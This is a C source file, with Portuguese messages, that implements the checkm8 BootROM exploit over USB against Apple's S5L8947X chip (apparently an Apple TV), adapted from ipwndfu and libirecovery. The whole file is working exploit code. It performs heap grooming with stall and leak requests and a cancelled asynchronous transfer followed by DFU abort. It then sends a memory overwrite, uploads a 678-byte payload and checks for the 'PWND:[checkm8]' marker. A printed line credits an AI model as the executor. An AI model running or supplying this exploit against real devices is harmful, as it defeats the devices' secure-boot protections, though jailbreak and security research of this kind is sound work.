// SPDX-License-Identifier: GPL-3.0-or-later
/* checkm8 restrito ao S5L8947X, derivado de Blackb0x/libirecovery/ipwndfu. */
#include <errno.h>
#include <libusb.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#define VID 0x05AC
#define PID_DFU 0x1227
#define PAYLOAD_MAX 0x2C000

struct async_result {
    int completed;
    int len;
};

static libusb_context *ctx;

static void async_cb(struct libusb_transfer *transfer)
{
    struct async_result *result = transfer->user_data;
    result->len = transfer->actual_length;
    result->completed = 1;
}

static int serial(libusb_device_handle *handle, char *text, size_t size)
{
    int n = libusb_get_string_descriptor_ascii(handle, 4, (unsigned char *)text, (int)size - 1);
    if (n < 0)
        return n;
    text[n] = 0;
    return n;
}

static libusb_device_handle *find_dfu(char *text, size_t size)
{
    for (int attempt = 0; attempt < 100; attempt++) {
        libusb_device **list;
        ssize_t count = libusb_get_device_list(ctx, &list);
        if (count < 0)
            return NULL;
        for (ssize_t i = 0; i < count; i++) {
            struct libusb_device_descriptor desc;
            if (libusb_get_device_descriptor(list[i], &desc) != 0 ||
                desc.idVendor != VID || desc.idProduct != PID_DFU)
                continue;
            libusb_device_handle *handle;
            if (libusb_open(list[i], &handle) != 0)
                continue;
            if (serial(handle, text, size) >= 0) {
                libusb_free_device_list(list, 1);
                return handle;
            }
            libusb_close(handle);
        }
        libusb_free_device_list(list, 1);
        usleep(100000);
    }
    return NULL;
}

static int ctrl(libusb_device_handle *h, uint8_t bm, uint8_t req, uint16_t value,
                uint16_t index, unsigned char *data, uint16_t length, unsigned int timeout)
{
    return libusb_control_transfer(h, bm, req, value, index, data, length, timeout);
}

static void reset_close(libusb_device_handle *h)
{
    int rc = libusb_reset_device(h);
    printf("Reset USB: %d\n", rc);
    libusb_close(h);
}

static int stall(libusb_device_handle *h)
{
    return ctrl(h, 0x02, 3, 0, 0x80, NULL, 0, 10);
}

static int leak(libusb_device_handle *h)
{
    unsigned char buf[0x40];
    return ctrl(h, 0x80, 6, 0x304, 0x40A, buf, sizeof(buf), 1);
}

static int no_leak(libusb_device_handle *h)
{
    unsigned char buf[0x41];
    return ctrl(h, 0x80, 6, 0x304, 0x40A, buf, sizeof(buf), 1);
}

static int async_cancel(libusb_device_handle *h, const unsigned char *data, uint16_t length)
{
    unsigned char *buffer = malloc((size_t)length + 8);
    struct libusb_transfer *transfer = libusb_alloc_transfer(0);
    struct async_result result = {0, 0};
    if (!buffer || !transfer) {
        free(buffer);
        libusb_free_transfer(transfer);
        return -1;
    }
    memcpy(buffer + 8, data, length);
    libusb_fill_control_setup(buffer, 0x21, 1, 0, 0, length);
    libusb_fill_control_transfer(transfer, h, buffer, async_cb, &result, 0);
    transfer->flags |= LIBUSB_TRANSFER_FREE_BUFFER;
    int rc = libusb_submit_transfer(transfer);
    if (rc != 0) {
        fprintf(stderr, "libusb_submit_transfer: %d\n", rc);
        libusb_free_transfer(transfer);
        return -1;
    }
    usleep(100); /* libirecovery: 100 microssegundos. */
    rc = libusb_cancel_transfer(transfer);
    if (rc != 0 && rc != LIBUSB_ERROR_NOT_FOUND) {
        fprintf(stderr, "libusb_cancel_transfer: %d\n", rc);
        libusb_free_transfer(transfer);
        return -1;
    }
    while (!result.completed)
        libusb_handle_events_completed(ctx, &result.completed);
    libusb_free_transfer(transfer);
    return result.len;
}

static unsigned char *read_payload(const char *path, size_t *length)
{
    FILE *file = fopen(path, "rb");
    if (!file) {
        perror("payload");
        return NULL;
    }
    unsigned char *data = malloc(PAYLOAD_MAX + 1);
    if (!data) {
        fclose(file);
        return NULL;
    }
    *length = fread(data, 1, PAYLOAD_MAX + 1, file);
    fclose(file);
    if (*length != 678) {
        fprintf(stderr, "Payload esperado com 678 bytes, obtido %zu\n", *length);
        free(data);
        return NULL;
    }
    return data;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("Executor: Kimi K3.1 Pro; checkm8 nativo, sem escrita NAND.\n");
    if (argc != 2) {
        fprintf(stderr, "Uso: checkm8-native checkm8-payload-8947.bin\n");
        return 2;
    }
    size_t payload_len;
    unsigned char *payload = read_payload(argv[1], &payload_len);
    if (!payload)
        return 1;
    int rc = libusb_init(&ctx);
    if (rc != 0) {
        fprintf(stderr, "libusb_init: %d\n", rc);
        free(payload);
        return 1;
    }
    char text[512];
    libusb_device_handle *h = find_dfu(text, sizeof(text));
    if (!h) {
        fprintf(stderr, "Nenhuma Apple TV em SecureROM DFU\n");
        libusb_exit(ctx);
        free(payload);
        return 1;
    }
    if (strstr(text, "PWND:[checkm8]")) {
        printf("PWND já estava presente.\n");
        libusb_close(h);
        libusb_exit(ctx);
        free(payload);
        return 0;
    }
    if (strncmp(text, "CPID:8947 ", 10) != 0 || !strstr(text, "SRTG:[iBoot-1458.2]")) {
        fprintf(stderr, "CPID/SRTG incompatível\n");
        libusb_close(h);
        libusb_exit(ctx);
        free(payload);
        return 1;
    }
    printf("CPID 8947 e SRTG iBoot-1458.2 confirmados.\n");
    printf("Fase 1: preparação do heap.\n");
    int control_rc = stall(h);
    printf("Primeiro STALL: %d (esperado LIBUSB_ERROR_PIPE=-9)\n", control_rc);
    usleep(100);
    for (int i = 0; i < 626; i++) {
        control_rc = leak(h);
        if (i == 0)
            printf("Primeiro LEAK: %d (esperado LIBUSB_ERROR_TIMEOUT=-7)\n", control_rc);
        if ((i + 1) % 100 == 0)
            printf("Heap: %d/626\n", i + 1);
    }
    control_rc = no_leak(h);
    printf("Primeiro NO_LEAK: %d (esperado LIBUSB_ERROR_TIMEOUT=-7)\n", control_rc);
    reset_close(h);
    usleep(100);

    h = find_dfu(text, sizeof(text));
    if (!h) {
        fprintf(stderr, "Unidade não reencontrada na fase 2\n");
        goto fail;
    }
    unsigned char large[0x800];
    memset(large, 'A', sizeof(large));
    printf("Fase 2: transferência assíncrona e DFU_ABORT.\n");
    int sent = async_cancel(h, large, sizeof(large));
    printf("Transferência assíncrona: %d bytes\n", sent);
    if (sent < 0)
        goto fail_handle;
    ctrl(h, 0x21, 4, 0, 0, NULL, 0, 100);
    libusb_close(h);
    usleep(500000);

    h = find_dfu(text, sizeof(text));
    if (!h) {
        fprintf(stderr, "Unidade não reencontrada na fase 3\n");
        goto fail;
    }
    printf("Fase 3: overwrite e payload.\n");
    control_rc = stall(h);
    printf("STALL da fase 3: %d\n", control_rc);
    usleep(100);
    control_rc = leak(h);
    printf("LEAK da fase 3: %d\n", control_rc);
    unsigned char overwrite[0x660 + 28];
    memset(overwrite, 0, sizeof(overwrite));
    overwrite[0x660 + 20] = 0x00;
    overwrite[0x660 + 21] = 0x00;
    overwrite[0x660 + 22] = 0x00;
    overwrite[0x660 + 23] = 0x34;
    ctrl(h, 0, 0, 0, 0, overwrite, sizeof(overwrite), 100);
    rc = ctrl(h, 0x21, 1, 0, 0, payload, (uint16_t)payload_len, 100);
    printf("Payload: retorno USB %d; reset para execução.\n", rc);
    reset_close(h);
    usleep(500000);

    h = find_dfu(text, sizeof(text));
    if (!h) {
        fprintf(stderr, "Unidade não reencontrada na fase final\n");
        goto fail;
    }
    if (!strstr(text, "PWND:[checkm8]")) {
        fprintf(stderr, "Falha: PWND:[checkm8] ausente.\n");
        goto fail_handle;
    }
    printf("PWND:[checkm8] confirmado.\n");
    libusb_close(h);
    libusb_exit(ctx);
    free(payload);
    return 0;

fail_handle:
    libusb_close(h);
fail:
    libusb_exit(ctx);
    free(payload);
    return 1;
}
